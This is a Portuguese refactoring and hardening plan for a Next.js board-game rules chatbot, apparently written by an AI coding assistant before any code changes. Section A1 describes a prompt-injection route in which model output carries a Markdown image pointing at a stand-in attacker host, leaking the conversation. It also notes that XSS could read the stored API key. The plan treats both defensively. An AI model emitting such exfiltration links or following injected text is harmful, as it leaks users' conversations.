# Plano de refatoração do site (RuleBot)

Escrito em 2026-12-09, sobre o commit `6c4ba81`. **Só o plano:** nada foi alterado no código.
A execução segue as regras do [CLAUDE.md](../CLAUDE.md): testes primeiro (vermelho → verde),
`npm test` e `npm run typecheck` a cada lote, um commit por lote, push só com "sim".

## Como foi feita a análise

- `npx tsc --noEmit`: **0 erros**.
- `npx vitest run`: **86 arquivos, 1218 testes passando, 6 `todo`** (22 s). Nenhum eval foi rodado.
- `npx -y knip@5` (baixado pelo `npx` só para esta análise, **não instalado** no projeto).
  Falsos positivos do knip, que **não** são código morto:
  - `ingestion/tests/pglite_server.ts` e `@electric-sql/pglite-socket`: usados pelo `conftest.py` do pytest;
  - `tests/ui/__fixtures__/hardcoded.tsx`: amostra lida por `tests/ui/no-hardcoded-text.test.ts`;
  - tipos `*Props` exportados dos componentes: convenção, não vale apagar.
- Leitura de `lib/`, `app/`, `components/` (principais), `evals/`, `scripts/`, CI e configs.
  `ingestion/` (Python) só por cima: está pequeno e coberto por pytest; nada relevante achado lá.

## Resumo dos achados

O código está em bom estado: tipagem estrita, quase nenhum `any` fora dos testes, camadas
respeitadas na maior parte, e testes de comportamento fortes. Os problemas são de **acúmulo**
(fases P, R, X, O e M deixaram sobras e duplicações) e de **endurecimento** antes da Fase C
(login com cookie) e do app Android usar a API.

**Nenhum item deste plano precisa mudar o que vai para o modelo.** Por isso nenhum exige evals
pagos, *desde que* o teste "dourado" do item A4 continue passando. Se algum passo fizer esse
teste mudar, o passo para, e aí sim exige evals antes do commit (ver "Evals" no fim).

Legenda de custo: tokens do Claude para **executar** o item (ler, escrever testes, implementar,
rodar `npm test`/`typecheck`), ordem de grandeza.

---

## Alto impacto

### A1 · Sem cabeçalhos de segurança, e Markdown do modelo pode carregar imagens externas

**Onde:** `next.config.ts:6-14` (não há `headers()`), `middleware.ts:5` (só i18n),
`components/chat/markdown.tsx:47-60` (renderiza `img` e links vindos da resposta do modelo).

**Por que é problema:**
- A chave BYOK fica no `localStorage` (`lib/ui/key-storage.ts:18-22`). Qualquer XSS lê a chave.
  Sem `Content-Security-Policy` não há segunda barreira.
- Sem `frame-ancestors`/`X-Frame-Options`, o site pode ser embutido em outro (clickjacking no
  painel da chave). Sem `X-Content-Type-Options` e `Referrer-Policy`.
- O modelo pode escrever `![](https://atacante/?q=<conversa>)` (injeção vinda de um manual ou da
  própria pergunta): o navegador busca a imagem e vaza o texto da conversa. A chave não está no
  contexto do modelo, mas a conversa está.
- A Fase C vai trazer cookie de sessão: CSP e `frame-ancestors` passam a ser obrigatórios.

**O que fazer:**
1. Testes primeiro (vermelho):
   - `tests/lib/server/security-headers.test.ts`: uma função pura nova (ex.: `securityHeaders()`
     em `lib/server/security-headers.ts`) devolve os cabeçalhos esperados, com o host do PostHog
     em `connect-src` só quando a chave pública existe.
   - `tests/components/chat/markdown.test.tsx`: `![x](https://a/b.png)` **não** vira `<img>`
     (vira texto ou link); link continua com `rel="noopener noreferrer"`.
2. `next.config.ts`: `async headers()` aplicando os cabeçalhos a `/:path*`.
3. `markdown.tsx`: `disallowedElements={["img"]}` + `unwrapDisallowed`.
4. `npm run build` + `npm run start` local e conferir no navegador que nada quebrou (fonte Inter,
   PostHog, Storybook não é afetado).

**Decisões do usuário:**
- **D1.** CSP estrita com *nonce* exige middleware e deixa as páginas dinâmicas (acaba o
  `force-static` do catálogo e das páginas de jogo). A alternativa é CSP com
  `script-src 'self' 'unsafe-inline'` (mais fraca para scripts, mas mantém tudo estático e já
  bloqueia `connect-src`/`img-src`/`frame-ancestors`). Recomendo a segunda agora e a primeira na
  Fase C.
- **D2.** Bloquear imagens no Markdown das respostas (recomendado: os manuais não têm imagem por
  regra do projeto) ou só restringir por `img-src 'self'`.

**Risco / comportamento do chat:** médio para a página (CSP errada quebra scripts; verificar no
navegador). **Não muda** o que vai para o modelo; muda só a renderização de imagens. Sem evals.

**Custo:** ~80k tokens. Evals pagos: não.

---

### A2 · Erros 400/404/500 da `/api/chat` só em português e sem `code`

**Onde:** `lib/server/chat-handler.ts:194-197` (`"Requisição inválida"` + `issues` do Zod),
`:356-364` (`err.message` = `"Jogo não encontrado: x"`, `"Manual indisponível"`, `"Erro interno"`);
`lib/server/games-handler.ts:43`; `lib/core/errors.ts:5,15` (mensagens em pt-BR que viram resposta).

**Por que é problema:**
- Todos os outros erros da rota têm `code` estável (`missing_key`, `too_many_questions`…) e texto
  no idioma do site; estes não. O app Android (Fase D) vai depender de `code` para decidir o que
  mostrar, e hoje teria que comparar texto em português.
- O 400 devolve `parsed.error.flatten()`: expõe a estrutura interna do schema sem necessidade.
- O 404 devolve `err.message` do domínio: mensagem interna vazando para o cliente.

**O que fazer:**
1. Testes primeiro em `tests/lib/server/chat-handler.test.ts` (novo `describe`, sem mexer nos
   existentes): cada caso responde `{ code: "invalid_request" | "game_not_found" |
   "manual_unavailable" | "internal_error", error: <texto no idioma> }`, `en` em inglês, e o 400
   **não** traz `issues`.
2. Novas chaves em `lib/llm/friendly-errors.ts` (pt-BR e en, mesmas chaves; o teste de paridade já
   existe). Atenção: `lib/analytics/events.ts:21` usa as chaves como enum de `chat_error.kind`,
   então elas entram no plano de eventos automaticamente (conferir `tests/lib/analytics/events.test.ts`).
3. `handleChat` e `handleGames` usam as chaves novas. `lib/ui/chat-error.ts` já reconhece qualquer
   mensagem conhecida, então a tela passa a mostrar a mensagem certa em vez da genérica.
4. Documentar os `code` no README (seção da API) e no `README.en.md`.

**Decisões do usuário:**
- **D3.** Mudar o contrato público da API (remover `issues` do 400, trocar o texto do 404). É uma
  mudança *aditiva* para quem lê `code`, mas quebra quem compara o texto. Hoje só o site consome;
  o app Android ainda não. Recomendo fazer **antes** do app usar `/api/chat`.

**Risco / comportamento do chat:** baixo. Não muda o que vai para o modelo. Sem evals.

**Custo:** ~50k tokens. Evals pagos: não.

---

### A3 · Cache das feature flags cresce sem limite

**Onde:** `lib/server/flags.ts:33` (`new Map()`), `:51-57` (só grava, nunca remove).

**Por que é problema:** a chave do cache é o id anônimo **por conversa** (Fase X). Cada conversa
nova adiciona uma entrada que nunca sai, mesmo depois de expirar. Numa instância que vive muito
(Vercel Fluid Compute reaproveita instâncias), é vazamento de memória proporcional ao tráfego.

**O que fazer:**
1. Teste primeiro em `tests/lib/server/flags.test.ts` (arquivo novo; hoje `posthogFlags` é testado
   indiretamente em `retrieval-mode.test.ts` e `answer-style.test.ts`): com `maxEntries: 2` e
   relógio falso, 3 visitantes → o 1º volta a chamar o `fetch`; uma entrada expirada é refeita.
   Comportamento observável = número de chamadas ao `fetch` falso.
2. Opção `maxEntries` (padrão ~5 000) e remoção das expiradas ao gravar (ou LRU simples usando a
   ordem de inserção do `Map`).

**Decisões do usuário:** nenhuma (o limite padrão pode ser ajustado depois).

**Risco / comportamento do chat:** baixo; no pior caso, uma chamada a mais ao PostHog. Sem evals.

**Custo:** ~25k tokens. Evals pagos: não.

---

### A4 · `handleChat` grande demais (≈200 linhas) no arquivo que mais muda

**Onde:** `lib/server/chat-handler.ts:164-366` (403 linhas no total). Junto, problemas menores do
mesmo arquivo:
- `:295-300` `usageMetrics(...)` calculado duas vezes no `onFinish`;
- `:208` `as unknown as UIMessage[]` (cast duplo; repetido em `:398`);
- `:262` tipo `Omit<GenerationRecord, …8 campos…>` escrito inline;
- `:378-381` JSDoc órfão de `chatQuestion` parado em cima de `SESSION_ID`;
- `:309` TODO de logger estruturado;
- `chatQuestion` (`:395`) faz o mesmo `safeParse` que `handleChat` faz de novo (a rota chama os dois).

**Por que é problema:** chave, modelo, validação, limite, contexto, montagem das mensagens (cache),
streaming, métricas, telemetria e logs estão numa função só. Toda fase nova (P, R, X, O, M) mexeu
nela; a Fase C vai mexer de novo. É o lugar onde um erro quebra o cache do prompt sem ninguém ver.

**O que fazer:**
1. **Antes de tudo, teste "dourado"** (vermelho não se aplica: é teste de caracterização, deve
   passar já no código atual e é a rede de segurança). Em `tests/lib/server/chat-handler-golden.test.ts`:
   para `full_context` e `rag`, e para `anthropic`, `google` e `openai`, captura no modelo falso o
   `prompt` exato (papéis, conteúdo, `providerOptions`) e os `providerOptions` da geração, e compara
   com um valor fixo no teste (não snapshot automático). Esse teste garante que a refatoração não
   muda nada do que o modelo recebe.
2. Extrair, sem mudar comportamento, cada um com os testes que já existem passando:
   - `lib/server/chat-request.ts`: `resolveApiKey`, `resolveModel`, `chatSessionId`, `chatQuestion`
     e a validação → um `parseChatRequest(body, header, deps)` que devolve um resultado ou a
     `Response` de erro. Assim a rota faz o parse **uma vez** e passa o resultado.
   - `lib/server/chat-messages.ts`: `buildModelMessages(game, chunks, style, provider, stable)`,
     pura, testável sem stream.
   - `lib/server/chat-metrics.ts`: o `messageMetadata` e o `trace` do `onFinish`/`onError`.
   - `lib/server/log.ts`: `redact`/`loggableError` (hoje só usados aqui, mas a Fase C vai precisar).
3. Corrigir os pequenos itens da lista acima no caminho.
4. Opcional (ver D4): espalhar os testes de `chat-handler.test.ts` (974 linhas) pelos novos módulos.

**Decisões do usuário:**
- **D4.** Mover testes existentes de arquivo quando a função mudar de módulo. Pela regra do
  CLAUDE.md, mexer em teste pede aprovação. Proposta: **mover sem mudar nenhuma asserção**, e
  manter os testes de ponta a ponta em `chat-handler*.test.ts`.

**Risco / comportamento do chat:** médio (é o coração da rota), mitigado pelo teste dourado.
Não deve mudar nada para o modelo. **Se o teste dourado precisar mudar, parar e rodar evals.**

**Custo:** ~150k tokens. Evals pagos: não (sim só se o teste dourado mudar).

---

### A5 · CI não roda `next build` nem lint (e não há ESLint no projeto)

**Onde:** `.github/workflows/ci.yml:31-41`; `package.json` sem ESLint;
`tests/helpers/render-story.tsx:4` tem `eslint-disable` para um linter que não existe.

**Por que é problema:** erros que só aparecem no build (rota com export errado, página estática
que lê algo dinâmico, `outputFileTracingIncludes`, CSP do A1) só são vistos no deploy. Sem lint,
regras como hooks do React e imports não usados dependem de revisão.

**O que fazer:**
1. Passo `npm run build` no job `check` (com as variáveis padrão: `ALLOW_SERVER_KEY=false`, sem
   chaves; o catálogo do repositório tem só `manuais/exemplo`). Conferir que o build não precisa
   de segredo.
2. ESLint 9 com `eslint-config-next` (o `next lint` foi descontinuado no Next 15.5) e script
   `npm run lint`; rodar uma vez, corrigir o que aparecer em commits separados por tipo.
3. Opcional: `npm run build-storybook` no CI (as stories são exigidas pelo CLAUDE.md).

**Decisões do usuário:**
- **D5.** Adicionar ESLint (nova dependência de desenvolvimento e regra nova para quem contribui;
  atualizar `CONTRIBUTING.md`/`.en.md`). E se o build do Storybook entra no CI (deixa o CI ~1 min
  mais lento).

**Risco / comportamento do chat:** nenhum. Sem evals.

**Custo:** ~70k tokens (depende de quantos avisos o lint achar). Evals pagos: não.

---

## Médio impacto

### M1 · Código morto

| O quê | Onde | Quem usa |
|---|---|---|
| `isClaudeModelName`, `MODEL_FORMAT` (só Claude, anterior à Fase P) | `lib/core/model-name.ts:5-9`, re-export em `lib/ui/models.ts:3` | só `tests/ui/models.test.ts:82-84` |
| `NotImplementedError` ("remover quando ninguém usar") | `lib/core/errors.ts:20-26` | ninguém |
| `loadApiKey`/`saveApiKey`/`forgetApiKey` (API da F10) | `lib/ui/key-storage.ts:80-91` | só `tests/ui/key-storage.test.ts` |
| `posthogRetrievalFlag` | `lib/server/retrieval-mode.ts:24-27` | só `tests/lib/server/retrieval-mode.test.ts` |
| Re-exports `posthogFlags`, `retrievalModeOf` | `lib/server/answer-style.ts:4-5` | só `tests/lib/server/answer-style.test.ts:2` |
| Re-export `FRIENDLY_ERRORS` | `lib/llm/errors.ts:4` | só `tests/lib/llm/errors.test.ts:3` |
| Re-export de tipo `PosthogFlagOptions` | `lib/server/retrieval-mode.ts:12` | ninguém |
| `export` desnecessário em `MODEL_OPTIONS`, `NO_CHUNKS_NOTICE`, `MODEL_FORMAT`, `keywordQuery`, `ANSWER_STYLE_FLAG`, `RETRIEVAL_FLAG`, `TUTORIAL_PROMPT_FILE(_EN)`, `MIN_ANSWER_RATE`, `buttonVariants` | vários (saída do knip) | uso interno ou só testes |

**Por que é problema:** confunde quem lê (parece que o site aceita só Claude; parece que há duas
APIs de chave) e trava refatorações (A4, M2).

**O que fazer:**
1. Para cada item: os testes que só existem para o código morto saem junto; os que testam um
   comportamento ainda vivo por outro caminho são **redirecionados** para a API viva
   (ex.: `posthogRetrievalFlag` → `posthogFlags` + `retrievalModeOf`, que é o que o container usa).
2. `export` que só existe para teste: manter se o teste for de comportamento útil (ex.:
   `keywordQuery`, que protege contra injeção no `websearch_to_tsquery`); tirar dos outros.
3. `npm test`, `npm run typecheck`, rodar o knip de novo.

**Decisões do usuário:**
- **D6.** Apagar testes que só cobrem código morto e redirecionar outros (é "alterar teste", pede
  aprovação). Lista exata será mostrada antes do commit.
- **D7.** `lib/ui/key-storage.ts`: a chave `ebg.anthropicKey` continua a mesma; apagar os wrappers
  não apaga a chave salva de ninguém (confirmar que nenhuma story usa os wrappers: não usa).

**Risco / comportamento do chat:** nenhum. Sem evals.

**Custo:** ~40k tokens. Evals pagos: não.

---

### M2 · A mesma informação em vários lugares

| O quê | Onde |
|---|---|
| Cabeçalho `x-llm-key` copiado (o original é `server-only`) | `components/chat/chat-screen.tsx:42` e `lib/server/chat-handler.ts:79` |
| `textOf(UIMessage)` copiado | `components/chat/chat-screen.tsx:44` e `lib/server/chat-handler.ts:124` |
| Lista de modelos, preço, rótulo e padrão em 4 lugares | `lib/core/pricing.ts:16-26`, `lib/ui/models.ts:6,20-43`, `lib/env.ts:22`, texto em `lib/llm/friendly-errors.ts:16,36` |
| `topK = 8` duas vezes | `lib/config.ts:24` e `lib/server/container.ts:78` (`?? 8`) |
| `"full_context" \| "rag"` escrito à mão 3×, com o tipo `RetrievalMode` já existindo | `chat-handler.ts:70`, `llm-telemetry.ts:23`, `retrieval-mode.ts:7` |
| `"full-text" \| "vector"` duas vezes | `lib/core/types.ts:77`, `lib/core/schemas.ts:39`, `lib/env.ts:26` |
| Mesmo `preprocess(v === "" ? undefined : v)` 4× | `lib/env.ts:25,40,41,43,53` |
| "2.000 caracteres" escrito no texto, número vive em `MAX_QUESTION_CHARS` | `lib/llm/friendly-errors.ts:18,38` e `lib/core/limits.ts:7` |

**Por que é problema:** adicionar um modelo hoje exige mexer em 2 a 3 arquivos sem nada que
garanta que batem (ex.: um modelo na tela sem preço vira `costUsd: null` em silêncio). Mudar o
cabeçalho num lado só quebra o BYOK.

**O que fazer:**
1. Testes primeiro:
   - `tests/lib/core/models.test.ts`: todo modelo oferecido na tela tem preço; o padrão do servidor
     (`env`) é o mesmo da tela; cada modelo casa com o formato do seu provedor.
   - Teste que a mensagem `questionTooLong` contém `MAX_QUESTION_CHARS` formatado no idioma.
2. Criar `lib/core/models.ts` (puro): `{ id, provider, label, price, estimatedCostUsd }[]` e
   `DEFAULT_MODEL`. `pricing.ts` e `lib/ui/models.ts` passam a derivar dele.
3. `lib/core/api.ts` (puro): `API_KEY_HEADER` e `textOfParts`; servidor e tela importam dali.
4. `RetrievalMode` e `RetrieverKind` importados onde hoje há literais; `emptyToUndefined` em `env.ts`;
   `topK` só no `config.ts`.

**Decisões do usuário:**
- **D8.** O custo estimado por pergunta mostrado na tela (`costUsd` em `lib/ui/models.ts`) é medido
  à mão; pode continuar à mão dentro do catálogo novo (recomendado) ou ser calculado do preço com
  um tamanho de pergunta fixo (mudaria os números da tela).

**Risco / comportamento do chat:** baixo. Não muda o prompt; o padrão do modelo tem que continuar
`claude-haiku-5-5` (o teste acima garante). Sem evals.

**Custo:** ~70k tokens. Evals pagos: não.

---

### M3 · SDK de provedor fora de `lib/llm/provider.ts`

**Onde:** `scripts/buscar.ts:5,22` importa `@ai-sdk/openai` e repete `getEmbeddingModel`.

**Por que é problema:** viola a regra do CLAUDE.md. O motivo é real: `lib/llm/provider.ts` importa
`server-only`, que lança erro fora do Next (o `tsx` do script não tem a condição `react-server`).

**O que fazer (depende de D9):**
- Opção a: mover `getEmbeddingModel` para `lib/llm/embedding-provider.ts` sem `server-only` e
  registrar a exceção no CLAUDE.md ("SDK de provedor só em `lib/llm/provider.ts` e
  `lib/llm/embedding-provider.ts`").
- Opção b: rodar os scripts com `tsx --conditions=react-server` (o `server-only` vira arquivo vazio,
  como já acontece no Vitest) e importar `getEmbeddingModel` de `provider.ts`. Teste:
  `tests/scripts/` com um script mínimo que importa `provider.ts` sob essa condição.

**Decisões do usuário:**
- **D9.** Opção a (exceção documentada) ou b (recomendada: nenhuma regra muda, só o `package.json`).

**Risco:** nenhum para o chat. Sem evals. **Custo:** ~20k tokens.

---

### M4 · Testes fora do espelho de `lib/`

**Onde:** `tests/ui/` tem testes de `lib/ui/*` (`chat-analytics`, `chat-error`, `chat-error-kind`,
`citations`, `contrast`, `key-storage`, `models`), enquanto `tests/lib/ui/` já existe com
`chat-body.test.ts`. `tests/ui/auto-scroll.test.ts` testa `components/chat/auto-scroll.ts`.

**Por que é problema:** o CLAUDE.md pede espelho de `lib/` em `tests/`; hoje há duas pastas para
a mesma camada e é fácil não achar o teste de um módulo.

**O que fazer:** `git mv` dos 7 arquivos para `tests/lib/ui/` e do `auto-scroll` para
`tests/components/chat/` (o projeto `components` do Vitest roda em jsdom: conferir se o teste é
puro e pode ficar no projeto `unit`; se for, criar `tests/components/**/*.test.ts` no `include` do
`unit`). Ficam em `tests/ui/` só os testes transversais (`messages`, `no-hardcoded-text`, `theme`,
`i18n-middleware`). Atualizar a menção a `tests/ui/messages.test.ts` no CLAUDE.md se mudar.
Nenhuma asserção muda; a contagem de testes tem que continuar 1218.

**Decisões do usuário:** **D10.** Mover arquivos de teste (sem mudar conteúdo).

**Risco:** nenhum. Sem evals. **Custo:** ~25k tokens.

---

### M5 · Ajudantes de teste copiados em 6 arquivos

**Onde:** `tests/lib/server/chat-handler{,-answer-style,-metrics,-rate-limit,-refusal,-telemetry}.test.ts`
repetem `AZUL`, `AZUL_MANUAL`, `LLM`, `USER_KEY`, `setup/deps`, `body`, `sseChunks`, `flush`,
`okModel` (ver linhas 13-80 de cada um).

**Por que é problema:** uma mudança em `ChatDeps` (A4, Fase C) obriga a editar 6 cópias; cópias
divergem (`LLM.model` é `"mock"` num e `"claude-haiku-5-5"` nos outros).

**O que fazer:** `tests/helpers/chat.ts` com as fábricas; cada arquivo importa. **Nenhuma
asserção muda.** Fazer **antes** do A4.

**Decisões do usuário:** **D11.** Editar arquivos de teste (só o arranjo, não as asserções).

**Risco:** nenhum. Sem evals. **Custo:** ~40k tokens.

---

### M6 · Relatório dos evals rotula modelo e variante pelo ambiente do *runner*, não do servidor

**Onde:** `evals/runner.ts:24` (`ANSWER_STYLE` do terminal do eval, com cast sem validação) e
`:46` (`LLM_MODEL`/`LLM_EFFORT` do terminal do eval). `evals/runner.ts:26`: `EVAL_CONCURRENCY`
inválido vira `NaN`.

**Por que é problema:** o servidor (`npm run dev`) e o eval rodam em terminais diferentes; se as
variáveis não forem iguais nos dois, o relatório em `evals/results/` (e os números em
`docs/RESULTADOS.md`) ficam com o modelo ou a variante errados. O servidor **já manda** `model`,
`provider` e `answerStyle` no metadata de cada resposta (`AnswerMetrics`).

**O que fazer:**
1. Testes primeiro em `tests/evals/report.test.ts`: `buildReport` usa o modelo/variante vindos do
   metadata das respostas; se as respostas discordarem entre si, o relatório marca "misto".
   `EVAL_CONCURRENCY=abc` → erro claro.
2. `askBotMeasured` já lê o metadata (`evals/ask-bot.ts`): passar `model`/`answerStyle` adiante.

**Decisões do usuário:** nenhuma. (Os relatórios antigos não mudam.)

**Risco:** nenhum para o chat; testes usam `fetch` falso. **Custo:** ~35k tokens.
Evals pagos: **não** (só no próximo uso normal do `npm run eval`).

---

### M7 · `container.ts` lê variável de ambiente por fora do `env.ts` e tem dois segredos iguais

**Onde:** `lib/server/container.ts:49-52` lê `process.env.NEXT_PUBLIC_POSTHOG_*` direto (fora do
Zod de `lib/env.ts`); `:47,56,72-73,128` dois campos de segredo (`retrieval.secret` e
`flagSecret`) que são o mesmo valor; `:47-84` o objeto `retrieval` é montado e depois mutado.
`app/[locale]/page.tsx:17` e `app/[locale]/jogo/[id]/page.tsx:13,21,29` montam o container
inteiro (Neon, PostHog, retrievers) no build só para pegar o `store`.

**Por que é problema:** o CLAUDE.md diz que a configuração vem do ambiente só por `env.ts`/`config.ts`;
o id anônimo é calculado 2 a 3 vezes por pergunta com dois segredos que podem divergir numa
mudança futura; o build depende de toda a config do servidor.

**O que fazer:**
1. Testes primeiro: `tests/lib/env.test.ts` cobre `NEXT_PUBLIC_POSTHOG_KEY/HOST` (vazio = desligado,
   host não-https = EU). `tests/lib/server/container.test.ts` (novo): com env falso, flags e traces
   usam o mesmo id anônimo para o mesmo visitante.
2. Um `visitorSecret` só; `anonymousVisitorId` calculado uma vez na rota e passado adiante.
3. `getStore()` separado para as páginas (continua no container: a escolha de implementação não sai dali).

**Decisões do usuário:** nenhuma.

**Risco:** baixo; o id anônimo **tem que** continuar igual para o experimento 001 não misturar
variantes no meio (o teste do item garante que o valor não muda). Sem evals. **Custo:** ~50k tokens.

---

### M8 · Tipo do erro descoberto pelo texto da mensagem

**Onde:** `lib/server/chat-handler.ts:324`
(`friendlyErrorKey(friendlyErrorMessage(error, "pt-BR", provider))`), e `friendlyErrorKey`
(`lib/llm/friendly-errors.ts:110-118`) percorre todos os textos de todos os idiomas.

**Por que é problema:** gera o texto só para achar a chave de volta; duas mensagens iguais em
chaves diferentes trocariam o tipo em silêncio.

**O que fazer:** testes primeiro em `tests/lib/llm/errors.test.ts`: `friendlyErrorKind(error)`
devolve a chave para cada caso já coberto por `friendlyErrorMessage`. Depois
`friendlyErrorMessage = set[friendlyErrorKind(error)]`. O navegador continua usando
`friendlyErrorKey(texto)` (ele só recebe o texto), isso fica.

**Decisões do usuário:** nenhuma. **Risco:** nenhum. Sem evals. **Custo:** ~25k tokens.

---

## Baixo impacto

### B1 · Comentários desatualizados, órfãos ou em português

| Onde | Problema |
|---|---|
| `lib/core/types.ts:86` | "effort (Anthropic only)": desde a Fase P vale para os 3 provedores (`lib/llm/provider.ts:70-82`) |
| `lib/core/answer-mode.ts:3` | "instead of 4 excerpts": o `topK` é 8 (`lib/config.ts:24`) |
| `lib/core/retrievers/full-text.ts:7-14`, `lib/core/types.ts:43-45` | falam em "MVP" como se fosse o único modo; hoje há RAG |
| `lib/server/chat-handler.ts:237` | "In the MVP (FullTextRetriever) the question is ignored": vale só para um dos dois modos |
| `lib/server/chat-handler.ts:378-381` | JSDoc de `chatQuestion` solto acima de `SESSION_ID` |
| `components/chat/chat-view.tsx:41-46` | JSDoc do `ChatView` solto acima de `creditKey` |
| `lib/env.ts:6-9` | JSDoc do schema solto acima de `SERVER_KEY_VARS` |
| `lib/env.ts:137` | TODO em português (regra: comentários em inglês) |
| `lib/core/schemas.ts:10` | comentário em português |
| `lib/core/types.ts:73-74` | `import` no meio do arquivo |
| `tests/helpers/render-story.tsx:4` | `eslint-disable` sem ESLint (some ou passa a valer com A5) |

**O que fazer:** corrigir no lote de limpeza. Sem teste (só comentário). **Custo:** ~15k tokens.

### B2 · Seção "consulta pontual" escrita duas vezes no prompt

**Onde:** `lib/core/prompt.ts:81-86` (dentro de `SYSTEM_PROMPT`) e `:104-110` (`CONSULTA_CONTROL`),
com um `throw` no carregamento do módulo (`:134-137`) para garantir que batem.

**O que fazer:** teste primeiro: hash SHA-256 de `buildSystemPrompt("control")` e
`buildSystemPrompt("short_first")` fixo no teste (precisa passar **antes** e **depois**). Depois
montar `SYSTEM_PROMPT` a partir das partes e tirar o `throw`.

**Risco / comportamento do chat:** o texto do prompt **tem que** ficar idêntico byte a byte (o
hash garante; `PROMPT_VERSION` não muda). Se o hash mudar: **parar** — exigiria evals e quebraria o
cache. **Custo:** ~25k tokens. Evals pagos: não (se o hash não mudar).

### B3 · Cinco leituras de disco por pergunta para arquivos que só mudam no deploy

**Onde:** `lib/core/catalog.ts:44-53` (`exists` ×2 + `readFile` do `meta.json` a cada pergunta) e
`lib/core/retrievers/full-text.ts:19-23` (`exists` + `readFile` do `clean.md`).

**O que fazer:** teste primeiro em `tests/lib/infra/fs-manual-store.test.ts` ou num decorador
`CachedManualStore` (fake contando leituras): a 2ª pergunta do mesmo jogo não relê o disco; o
texto devolvido é idêntico (cache do prompt). Escolha no `container.ts`.

**Decisões do usuário:** **D12.** Vale a pena? O ganho é pequeno (leituras locais são rápidas) e
adiciona estado. Recomendo deixar para quando houver medida de latência mostrando o custo.

**Risco:** baixo. Sem evals. **Custo:** ~30k tokens.

### B4 · Dependências não declaradas

**Onde (knip):** `@next/env` (`scripts/buscar.ts:4`, `scripts/db-migrate.ts:4`) e `@ai-sdk/provider`
(`tests/lib/llm/provider.test.ts`) vêm de carona com `next` e `ai`; `postcss` vem com
`@tailwindcss/postcss`.

**O que fazer:** declarar `@next/env` e `@ai-sdk/provider` em `devDependencies` (versões que já
estão no `package-lock.json`). Opcional: `knip.json` com os falsos positivos acima e um script
`npm run knip`.

**Decisões do usuário:** **D13.** Adotar o knip como script do projeto (e no CI) ou só usar de vez
em quando via `npx`.

**Risco:** nenhum. **Custo:** ~15k tokens.

### B5 · Miudezas

- `lib/ui/contrast.ts`: só usado por `tests/ui/theme.test.ts`; é ferramenta de teste morando em
  `lib/`. Mover para `tests/helpers/` (com o próprio teste) ou deixar (decisão menor, sem custo
  real). ~10k.
- `lib/ui/chat-analytics.ts:47-58`: contador global de perguntas no módulo + `resetQuestionCount`
  só para teste. Aceitável no navegador; só documentar. ~0.
- `lib/core/manual-lint.ts:92-233`: `lintManual` com ~140 linhas. Bem testado (433 linhas de
  teste); dividir em `lintGlossary`/`lintPages`/`lintMarkers` só se for mexer nele. ~40k se fizer.
- `i18n/navigation.ts`: exporta `redirect`, `useRouter`, `getPathname` sem uso: é o padrão do
  next-intl, deixar.

---

## Resumo

### Custo total estimado

| Item | Custo (tokens Claude) | Evals pagos |
|---|---|---|
| A1 cabeçalhos/CSP/imagens | ~80k | não |
| A2 erros da API com `code` | ~50k | não |
| A3 cache das flags | ~25k | não |
| A4 dividir `handleChat` | ~150k | não (sim se o teste dourado mudar) |
| A5 build + lint no CI | ~70k | não |
| M1 código morto | ~40k | não |
| M2 fonte única de modelos/constantes | ~70k | não |
| M3 SDK no `buscar.ts` | ~20k | não |
| M4 espelho dos testes | ~25k | não |
| M5 ajudantes de teste | ~40k | não |
| M6 relatório dos evals | ~35k | não |
| M7 container | ~50k | não |
| M8 tipo do erro | ~25k | não |
| B1 comentários | ~15k | não |
| B2 prompt sem duplicação | ~25k | não (se o hash não mudar) |
| B3 cache de leitura | ~30k | não |
| B4 dependências | ~15k | não |
| B5 miudezas | ~10–50k | não |
| **Total** | **~800k–850k** | **nenhum previsto** |

Sem B3 e sem a divisão do `manual-lint` (os dois opcionais): **~730k**.

### Ordem sugerida (cada lote = um commit)

1. **Limpeza sem risco:** B1 + M1 + B4. Diminui a superfície antes de mexer de verdade. (~70k)
2. **Testes organizados:** M4 + M5 (só arranjo, mesma contagem de testes). Pré-requisito do A4. (~65k)
3. **Fonte única:** M2 + M8. (~95k)
4. **Teste dourado da rota** (primeira parte do A4), sozinho, para ficar como rede de segurança. (~40k)
5. **Dividir `handleChat`** (resto do A4). (~110k)
6. **Erros da API com `code`:** A2 (fica mais fácil depois do 5). (~50k)
7. **Servidor:** A3 + M7. (~75k)
8. **Segurança:** A1. (~80k)
9. **CI:** A5 (build primeiro; ESLint em commits seguintes, um por tipo de correção). (~70k)
10. **Ferramentas:** M3 + M6. (~55k)
11. **Opcionais:** B2, B3, B5. (~65k–105k)

O lote 8 (A1) pode subir para logo depois do 1 se a Fase C for começar antes do resto.

### Decisões pendentes (consolidadas)

| # | Decisão | Item | Recomendação |
|---|---|---|---|
| D1 | CSP com *nonce* (páginas dinâmicas) ou com `'unsafe-inline'` (continua estático) | A1 | `'unsafe-inline'` agora; nonce na Fase C |
| D2 | Bloquear imagens no Markdown das respostas ou só `img-src 'self'` | A1 | bloquear |
| D3 | Mudar o contrato de erro da `/api/chat` (tirar `issues`, trocar texto do 404, `code` em todos) | A2 | sim, antes do app Android usar a rota |
| D4 | Mover testes do `chat-handler.test.ts` para os módulos novos (sem mudar asserções) | A4 | sim |
| D5 | Adicionar ESLint e (opcional) build do Storybook no CI | A5 | ESLint sim; Storybook opcional |
| D6 | Apagar testes que só cobrem código morto / redirecionar outros | M1 | sim, com a lista mostrada antes |
| D7 | Apagar os wrappers `loadApiKey`/`saveApiKey`/`forgetApiKey` | M1 | sim (a chave salva continua) |
| D8 | Custo por pergunta na tela: continua medido à mão ou calculado | M2 | à mão |
| D9 | `buscar.ts`: exceção na regra do SDK ou `tsx --conditions=react-server` | M3 | `--conditions` |
| D10 | Mover testes de `tests/ui/` para `tests/lib/ui/` | M4 | sim |
| D11 | Juntar ajudantes de teste em `tests/helpers/chat.ts` | M5 | sim |
| D12 | Cache de leitura dos manuais | B3 | adiar |
| D13 | knip como script/CI | B4 | script sim, CI depois |

### Evals

Nenhum item foi desenhado para mudar o que vai para o modelo. Dois itens têm uma trava explícita:

- **A4:** teste dourado do prompt completo (mensagens + `providerOptions`) para os 2 modos × 3 provedores.
- **B2:** hash do texto do system prompt.

Se qualquer um desses mudar, o passo para e precisa de evals antes do commit
(`npm run eval` com o modelo padrão e `RETRIEVAL_MODE` `full_context` e `rag`; com o Haiku 5.5
custa poucos centavos de dólar por rodada, mas gasta tokens: **perguntar antes**, como diz o PLANO).
